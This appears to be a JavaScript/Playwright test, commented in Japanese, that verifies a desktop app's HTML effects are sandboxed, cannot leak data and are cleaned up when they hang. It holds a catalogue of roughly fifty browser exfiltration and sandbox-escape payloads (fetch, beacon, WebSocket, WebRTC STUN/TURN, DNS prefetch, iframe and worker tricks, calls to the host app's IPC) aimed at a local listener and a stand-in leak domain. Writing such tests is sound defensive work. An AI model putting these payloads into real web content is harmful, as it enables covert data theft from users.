// 本体（exe）で、HTML をまるごとエフェクトにしたもの（ADR 0012 判断4・0013・0036）を確かめる：外へ出られない・固まっても片付く・道具を取り込める。
// 使い方：npm run web → cargo build --release → npm run test:app:html　（道具の取り込みだけ、本物のネットを使う。NONET=1 なら飛ばす）
// 外へ出たかは、相手の口に届いたかと、ブラウザの通信の記録（netlog）の両方で見る。記録には、名前を調べただけ（DNS）でも残る。
import { chromium } from "playwright-core";
import { spawn } from "node:child_process";
import dgram from "node:dgram";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";

const root = path.resolve(import.meta.dirname, ".."), dir = fs.mkdtempSync(path.join(os.tmpdir(), "sceneplus-html-")), log = path.join(dir, "net.json");
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
let failed = 0;
const check = (name, ok, more = "") => {
  if (!ok) failed++;
  console.log(`${ok ? "○" : "×"} ${name}${ok ? "" : `　${JSON.stringify(more)?.slice(0, 1500)}`}`);
};
// ───── 待ち受ける口。ここに何か届いたら、外へ出られたということ ─────
const hits = [], server = http.createServer((q, r) => { hits.push(q.url); r.end("x"); }), udp = dgram.createSocket("udp4");
server.on("upgrade", (q, s) => { hits.push("ws " + q.url); s.destroy(); });
udp.on("message", () => hits.push("udp"));
await new Promise((ok) => server.listen(0, "127.0.0.1", ok));
await new Promise((ok) => udp.bind(0, "127.0.0.1", ok));
const U = `http://127.0.0.1:${server.address().port}`, STUN = `127.0.0.1:${udp.address().port}`;

/** 持ち出すやり方。U：待ち受けている口 / D：名前だけ調べさせる相手 / T：許している道具の置き場所に、しまっていない住所で頼む */
const WAYS = `
const U = "${U}/", D = (n) => n + ".leakmark.example.com", T = "https://cdn.jsdelivr.net/leakmark/", S = "${STUN}";
const add = (tag, props, to = document.head) => { const e = document.createElement(tag); for (const k in props) e.setAttribute(k, props[k]); to.append(e); return e; };
const css = (t) => add("style", {}).textContent = t, child = (p = {}) => add("iframe", p, document.body);
const rtc = (W, urls) => { const p = new W.RTCPeerConnection({ iceServers: [{ urls, username: "x", credential: "x" }] }); p.createDataChannel("x"); return p.createOffer().then((o) => p.setLocalDescription(o)); };
const RTC = "const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:" + S + "' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o));", tag = (c) => "<script>" + c + "<" + "/script>";
const ways = {
  fetch: () => fetch(U + "fetch"), fetchtool: () => fetch(T + "fetch?secret"), fetchnocors: () => fetch(U + "nocors", { mode: "no-cors", method: "POST", body: "x" }), keepalive: () => fetch(U + "keepalive", { keepalive: true, mode: "no-cors" }),
  xhr: () => { const x = new XMLHttpRequest(); x.open("GET", U + "xhr"); x.send(); }, beacon: () => { if (!navigator.sendBeacon(U + "beacon", "x")) throw Error(); }, websocket: () => { new WebSocket(U.replace("http", "ws") + "ws"); }, websockettool: () => { new WebSocket("wss://cdn.jsdelivr.net/leakmark"); }, eventsource: () => { new EventSource(U + "es"); },
  img: () => { new Image().src = U + "img"; }, imgtool: () => { new Image().src = T + "img?secret"; }, script: () => add("script", { src: U + "script" }), scripttool: () => add("script", { src: T + "script?secret" }), module: () => import(U + "module"), moduletool: () => import(T + "module?secret"),
  css: () => add("link", { rel: "stylesheet", href: U + "css" }), cssimport: () => css("@import url(" + U + "cssimport)"), cssbg: () => css("body { background: url(" + U + "cssbg) }"), font: () => { css("@font-face { font-family: zz; src: url(" + U + "font) } body { font-family: zz }"); document.body.append("あ a"); },
  video: () => add("video", { src: U + "video", preload: "auto" }, document.body).load(), object: () => add("object", { data: U + "object", type: "image/png" }, document.body), embed: () => add("embed", { src: U + "embed" }, document.body), form: () => add("form", { action: U + "form", target: "_blank" }, document.body).submit(),
  prefetch: () => add("link", { rel: "prefetch", href: U + "prefetch" }), preload: () => add("link", { rel: "preload", as: "script", href: U + "preload" }), modulepreload: () => add("link", { rel: "modulepreload", href: U + "modulepreload" }), manifest: () => add("link", { rel: "manifest", href: U + "manifest" }), icon: () => add("link", { rel: "icon", href: U + "icon" }),
  speculation: () => { add("script", { type: "speculationrules" }).textContent = JSON.stringify({ prefetch: [{ source: "list", urls: [U + "speculation"], eagerness: "immediate" }] }); },
  worker: () => { new Worker(URL.createObjectURL(new Blob(["fetch('" + U + "worker').catch(()=>{}); try { new WebSocket('" + U.replace("http", "ws") + "worker') } catch {} try { importScripts('" + U + "importScripts') } catch {}"]))); },
  iframe: () => child({ src: U + "iframe" }), childblank: () => { const w = child().contentWindow; w.eval("fetch('" + U + "childblank').catch(()=>{}); new Image().src='" + U + "childblankimg'"); }, childsrcdoc: () => child({ srcdoc: "<img src='" + U + "srcdocimg'>" + tag("fetch('" + U + "srcdoc')") }), childblob: () => child({ src: URL.createObjectURL(new Blob([tag("fetch('" + U + "blob')")], { type: "text/html" })) }),
  popup: () => { if (!window.open(U + "popup")) throw Error(); }, webtransport: () => new WebTransport("https://" + S + "/x").ready,
  rtcstun: () => rtc(window, "stun:" + S), rtcturn: () => rtc(window, "turn:" + S + "?transport=tcp"), rtcchild: () => rtc(child().contentWindow, "stun:" + S), rtcsrcdoc: () => child({ srcdoc: tag(RTC) }), rtcjsurl: () => child({ src: "javascript:" + RTC }),
  dnsprefetch: () => add("link", { rel: "dns-prefetch", href: "//" + D("dnsprefetch") }), preconnect: () => add("link", { rel: "preconnect", href: "https://" + D("preconnect") }), dnsfetch: () => fetch("http://" + D("fetch") + "/"), dnsimg: () => { new Image().src = "https://" + D("img") + "/"; }, dnsrtc: () => rtc(window, "stun:" + D("rtc") + ":3478"),
  command: () => fetch("http://ipc.localhost/first_board", { method: "POST", body: "{}" }).then((r) => { if (r.ok) window.stolen = "command"; }), command2: () => window.__TAURI_INTERNALS__.invoke("first_board").then(() => { window.stolen = "command2"; }), command3: () => { window.chrome.webview.postMessage("x"); },
  parent: () => { window.stolen = parent.document.title; }, siblings: () => { for (let i = 0; i < parent.length; i++) if (parent[i] !== window) window.stolen = "ほかの小窓が見える"; }, storage: () => indexedDB.open("x"), otherpage: () => fetch("http://fx.boxes.localhost/").then((r) => { if (r.ok) window.stolen = "ほかのページ"; }), panelpage: () => fetch("http://tauri.localhost/index.html").then((r) => { if (r.ok) window.stolen = "アプリのページ"; }),
};
`;
const page = (title, code, head = "") => `<!DOCTYPE html>\n<html><head><meta charset="utf-8"><title>${title}</title>${head}</head>\n<body>\n<script>\n${code}\n</script>\n</body></html>\n`;
const color = (c) => `document.body.innerHTML += "<div style='position:fixed;inset:0;background:${c}'></div>";`;
const put = (id, name, text, show = {}) => {
  fs.mkdirSync(path.join(dir, "effects", id), { recursive: true });
  fs.writeFileSync(path.join(dir, "effects", id, "effect.json"), JSON.stringify({ version: 2, id, name, show: { mode: null, seconds: null, out: null, ...show }, shot: 0.5, nodes: [], wires: [], html: { text, clear: false } }));
};
put("my-b1leak", "持ち出し", page("持ち出し", `${WAYS}window.tried = {}; addEventListener("keydown", () => { for (const [k, f] of Object.entries(ways)) Promise.resolve().then(f).then(() => { tried[k] = "例外なし"; }, (e) => { tried[k] = "×" + String(e).slice(0, 60); }); });`), { mode: "toggle" });
// ページごと、よそへ移る
put("my-b2go", "移る", page("移る", `addEventListener("keydown", () => { location.href = "${U}/location?secret"; });`), { mode: "toggle" });
put("my-b3meta", "移る2", page("移る2", `addEventListener("keydown", () => { const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=${U}/metarefresh"; document.head.append(m); });`), { mode: "toggle" });
put("my-b6file", "移る3", page("移る3", `addEventListener("keydown", () => { const a = document.createElement("a"); a.href = "${U}/download"; a.download = "x"; document.body.append(a); a.click(); });`), { mode: "toggle" });
put("my-b4hang", "固まる", page("固まる", `${color("#f00")} addEventListener("keydown", () => { for (;;); });`));
put("my-b7twice", "見張り", page("見張り", `addEventListener("keydown", () => console.log("見張り：叩いた")); addEventListener("keyup", () => console.log("見張り：離した"));`), { mode: "toggle" });
put("my-b5sound", "音", page("音", `addEventListener("keydown", async () => { const a = new AudioContext(); await a.resume(); document.title = a.state; ${color("#00f")} });`), { mode: "hold" });

const app = spawn(path.join(root, "app/target/release/sceneplus.exe"), ["demo", dir, "wait"], { env: { ...process.env, WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS: `--remote-debugging-port=9338 --log-net-log="${log}" --net-log-capture-mode=IncludeSensitive` } });
const ended = new Promise((ok) => app.on("exit", ok));
try {
  let browser;
  for (let i = 0; !browser && i < 60; i++) browser = await chromium.connectOverCDP("http://127.0.0.1:9338").catch(() => wait(250));
  const find = async (ends) => { for (let i = 0; i < 80; i++) { const p = browser.contexts().flatMap((c) => c.pages()).find((p) => ends.includes(p.url().replace(/^\w+:\/\/[^/]+/, ""))); if (p) return p; await wait(100); } };
  const overlay = await find(["/overlay.html"]), panel = await find(["/index.html", "/"]);
  await panel.waitForFunction(() => document.querySelectorAll(".face[style*=blob]").length === 19, null, { timeout: 60000 });
  check("HTML のエフェクトも、小さな絵ができる", true);
  const card = (name) => panel.locator(".cards.mine .card").filter({ has: panel.locator(".name", { hasText: new RegExp(`^${name}$`) }) }), frame = (id, on = overlay) => on.frames().find((f) => f.url().startsWith(`http://fx.${on === overlay ? "o" : "p"}-${id}.`));
  const show = async (name) => { await card(name).click(); await panel.getByRole("button", { name: "画面に出してみる" }).click(); };
  const until = async (f, ms = 8000) => { for (const end = Date.now() + ms; Date.now() < end; await wait(100)) if (await f()) return true; return false; };

  // ───── 音 ─────
  await show("音");
  check("透明な画面に、別の住所の小窓で出て、音も鳴らせる", (await until(() => frame("my-b5sound"))) && (await until(() => frame("my-b5sound")?.title().then((t) => t === "running", () => false))), overlay.frames().map((f) => f.url()));
  check("離したあと、片付く", await until(() => !frame("my-b5sound")), overlay.frames().map((f) => f.url()));

  // ───── 持ち出し ─────
  const before = hits.length;
  check("待ち受けている口は、動いている（ほかのプログラムからは届く）", (await fetch(`${U}/test`).then((r) => r.ok)) && hits.length === before + 1);
  hits.length = 0;
  await show("持ち出し");
  await until(() => frame("my-b1leak"));
  await until(() => frame("my-b1leak")?.evaluate(() => Object.keys(window.tried).length > 40).catch(() => false), 4000);
  await wait(2500);
  const f = frame("my-b1leak"), got = f && (await f.evaluate(() => ({ tried: window.tried, stolen: window.stolen ?? null, origin, rtc: typeof RTCPeerConnection, ways: Object.keys(ways).length })));
  check("やり方を全部試した", !!got && got.ways > 45 && Object.keys(got.tried).length > 40, got);
  check("ページは、どこの住所でもない扱い（ほかの小窓・親・命令に、手が届かない）", got?.origin === "null" && got.stolen === null, got);
  check("待ち受けた口には、何も届かない", hits.length === 0, [hits, got?.tried]);
  // ───── 出してみたものを、キーで消す（ADR 0039） ─────
  const heard = [], hear = (m) => m.text().startsWith("見張り") && heard.push(m.text().slice(4));
  overlay.on("console", hear);
  await show("見張り");
  await until(() => heard.length === 2);
  await panel.keyboard.press("KeyA");
  check("消すために叩いたことは、ページに知らせない（出だしの動きが、もう一度始まらない）", (await until(() => !frame("my-b7twice"), 3000)) && heard.join() === "叩いた,離した", heard);
  await panel.keyboard.press("Enter");
  check("出たままのものは、どのキーでも消える", await until(() => !frame("my-b1leak"), 3000), overlay.frames().map((f) => f.url()));
  await show("持ち出し");
  await until(() => frame("my-b1leak"));
  await wait(700);
  await panel.keyboard.press("Escape");
  check("Esc でも消える", await until(() => !frame("my-b1leak"), 3000), overlay.frames().map((f) => f.url()));
  await card("音").dblclick();
  await panel.locator(".makebar").waitFor();
  await panel.keyboard.down("KeyH");
  check("エディターでは、割り当てていないキーで、透明な画面に出る", await until(() => frame("my-b5sound")), overlay.frames().map((f) => f.url()));
  await wait(1000);
  check("押している間は、出たまま", !!frame("my-b5sound"), overlay.frames().map((f) => f.url()));
  await panel.keyboard.up("KeyH");
  check("離すと消える", await until(() => !frame("my-b5sound"), 4000), overlay.frames().map((f) => f.url()));
  await panel.getByRole("button", { name: "パネル", exact: true }).click();
  for (const name of ["移る", "移る2", "移る3"]) await show(name);
  await wait(2000);
  check("ページごと移っても、届かない", hits.length === 0, hits);

  // ───── 固まる ─────
  await show("固まる");
  const from = Date.now();
  check("固まったら、数秒で消える", (await until(() => frame("my-b4hang"), 2000)) && (await until(() => !frame("my-b4hang"), 9000)), overlay.frames().map((f) => f.url()));
  console.log(`　固まってから消えるまで ${((Date.now() - from) / 1000).toFixed(1)}秒`);
  check("固まったことが、パネルに出る", await until(async () => (await panel.locator(".toast").innerText()).includes("動きが止まった"), 3000), await panel.locator(".toast").innerText());
  await show("音");
  check("ほかのエフェクトは、そのまま使える", await until(() => frame("my-b5sound")), overlay.frames().map((f) => f.url()));

  // ───── 道具を取り込む（本物のネットから） ─────
  if (!process.env.NONET) {
    const three = page("立方体", `import * as THREE from "three"; import { RoundedBoxGeometry } from "three/addons/geometries/RoundedBoxGeometry.js";
const r = new THREE.WebGLRenderer({ alpha: true, preserveDrawingBuffer: true }), s = new THREE.Scene(), c = new THREE.PerspectiveCamera(50, innerWidth / innerHeight, 0.1, 100);
r.setSize(innerWidth, innerHeight); document.body.append(r.domElement); c.position.z = 4;
const m = new THREE.Mesh(new RoundedBoxGeometry(2, 2, 2), new THREE.MeshBasicMaterial({ color: 0x00ff80 })); s.add(m);
let on = false; addEventListener("keydown", () => { on = true; });
r.setAnimationLoop((t) => { m.rotation.y = t / 1000; m.visible = on; r.render(s, c); });`, `<style>body{margin:0;overflow:hidden}</style><link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Orbitron:wght@900&display=swap">
<script type="importmap">{ "imports": { "three": "https://cdn.jsdelivr.net/npm/three@0.170.0/build/three.module.js", "three/addons/": "https://cdn.jsdelivr.net/npm/three@0.170.0/examples/jsm/" } }</script><script src="https://unpkg.com/dayjs"></script>`).replace("<script>\nimport", '<script type="module">\nimport');
    await panel.getByRole("button", { name: "AI に作ってもらう" }).click();
    await panel.getByRole("button", { name: "HTML をまるごと" }).click();
    await panel.getByLabel("返ってきた答え").fill(three);
    await panel.getByRole("button", { name: "この HTML を使う" }).click();
    check("道具を取り込む", await until(async () => (await panel.locator(".toast").innerText()).includes("道具を取り込みました"), 60000), await panel.locator(".toast").innerText());
    console.log("　" + (await panel.locator(".toast").innerText()));
    const id = fs.readdirSync(path.join(dir, "effects")).find((n) => !n.startsWith("my-b"));
    check("three.js と、その部品と、飛ばされる住所の道具が動く", await until(() => frame(id, panel)?.evaluate(() => { const g = document.querySelector("canvas")?.getContext("webgl2"); if (!g || typeof dayjs !== "function") return false; const p = new Uint8Array(4); g.readPixels(g.drawingBufferWidth / 2, g.drawingBufferHeight / 2, 1, 1, g.RGBA, g.UNSIGNED_BYTE, p); return p[1] > 200; }).catch(() => false), 8000), await panel.locator(".htmlpanel").innerText());
    check("うまく動かないところが無い", (await panel.locator(".htmlpanel .trouble").count()) === 0, await panel.locator(".htmlpanel").innerText());
    fs.mkdirSync(path.join(root, "test/out"), { recursive: true });
    await wait(1200);
    await panel.screenshot({ path: path.join(root, "test/out/app-html.png") });
    await panel.getByRole("button", { name: "画面に出してみる" }).click();
    check("透明な画面でも動く", await until(() => frame(id)?.evaluate(() => !!document.querySelector("canvas") && document.fonts.size > 0).catch(() => false)), overlay.frames().map((f) => f.url()));
  }
  await panel.close({ runBeforeUnload: false }).catch(() => {});
} catch (e) {
  failed++;
  console.log("× 途中で止まりました", e);
}
if ((await Promise.race([ended, wait(8000).then(() => "終わらない")])) === "終わらない") { app.kill(); await ended; }
await wait(1500);
// ───── 通信の記録 ─────
const net = fs.existsSync(log) ? fs.readFileSync(log, "utf8") : "", events = net.split("\n");
const types = (() => { const m = /"logEventTypes":(\{[^}]*\})/.exec(net); return m ? JSON.parse(m[1]) : {}; })(), name = Object.fromEntries(Object.entries(types).map(([k, v]) => [v, k]));
const lines = events.filter((l) => /leakmark|\/leak/.test(l)), kinds = new Map();
for (const l of lines) { const t = name[/"type":(\d+)/.exec(l)?.[1]] ?? "?"; kinds.set(t, [...(kinds.get(t) ?? []), l.slice(0, 300)]); }
// 名前を調べに行った（システムや DNS サーバーに聞いた）記録と、つないだ記録
const wentOut = [...kinds].filter(([t]) => /^(HOST_RESOLVER_SYSTEM_TASK|HOST_RESOLVER_DNS_TASK|DNS_TRANSACTION|SOCKET_|TCP_CONNECT|UDP_|SSL_|QUIC_)/.test(t));
check("通信の記録が取れている", events.length > 200 && Object.keys(types).length > 100, [events.length, Object.keys(types).length]);
check("持ち出し先の名前を、調べにも、つなぎにも行かない", wentOut.length === 0, wentOut);
console.log("　持ち出しの記録に出てくる種類：" + ([...kinds].map(([t, l]) => `${t} ${l.length}`).join("・") || "無し"));
server.close(); udp.close();
await fs.promises.rm(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 250 }).catch(() => console.log("　片付けられなかったフォルダ：" + dir));
console.log(failed ? `${failed} 件が思ったとおりでない` : "全部、思ったとおり");
process.exit(failed ? 1 : 0);
